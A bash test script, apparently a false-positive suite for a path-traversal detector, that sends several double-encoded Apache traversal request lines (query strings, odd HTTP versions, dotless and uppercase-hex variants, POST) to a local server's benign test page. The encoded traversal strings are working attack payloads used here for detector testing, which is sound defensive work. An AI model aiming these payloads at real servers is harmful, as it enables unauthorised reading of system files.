#!/bin/bash
# FALSE-POSITIVE suite: apply the same technique as the leak suites — request
# line / request target manipulation (query, versions, encoded traversal
# variants, methods) — but serve a benign TEST PAGE instead of /etc/passwd. The
# test page (fptest.html, placed in the Apache webroot) carries the marker
# "FPTEST" and no "root:x:" line. A technique-based detector that flags the
# request-line manipulation would raise a FALSE POSITIVE on benign content:
# expected no leak, actual leak of the benign page.
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/htdocs/fptest.html"
NODOT="/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/usr/local/apache2/htdocs/fptest.html"
HEXUP="/icons/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/.%%32%45/usr/local/apache2/htdocs/fptest.html"

# Override check(): "leak" = the benign test page was served (marker FPTEST
# present AND no root:x:). All cases assert expected leak=no, so the confusion
# matrix classifies them as false_positive. Also appends one analysis row to
# the category results.csv.
check() {
    local name="$1"; local log="$2"
    local leak=no
    if grep -q "FPTEST" "$log" && ! grep -q "root:x:" "$log"; then
        leak=yes
    fi
    local res=FAIL reason
    if [ "$leak" = "yes" ]; then
        res=PASS
        echo "PASS: $name (leak=yes expected leak=no)"
        PASS=$((PASS+1))
        reason="false positive: benign test page served (marker FPTEST present, no /etc/passwd)"
    else
        echo "FAIL: $name (expected leak=no, got $leak)"
        FAIL=$((FAIL+1))
        reason="no false positive: benign test page not served (FPTEST marker absent)"
    fi
    csv_row "$name" "$log" no "$leak" "$res" "$reason"
}

evasion "1. Query string appended to the traversal"
raw_case fp1_query "GET $TARGET?x=1 HTTP/1.1" no

evasion "2. Non-existent HTTP version tolerated (served as 1.1)"
raw_case fp2_version_99 "GET $TARGET HTTP/9.9" no

evasion "3. Dotless double-encoded traversal to the test page"
raw_case fp3_dotless "GET $NODOT HTTP/1.1" no

evasion "4. POST with body to the traversal"
send_req fp4_post_body POST "$TARGET" HTTP/1.1 $'Content-Length: 5\r\n' "Host: localhost:$PORT" "hello"

evasion "5. Uppercase hex escapes in the traversal"
raw_case fp5_hex_upper "GET $HEXUP HTTP/1.1" no

evasion "6. Leading dot before the traversal"
raw_case fp6_leading_dot "GET /./icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/htdocs/fptest.html HTTP/1.1" no

finish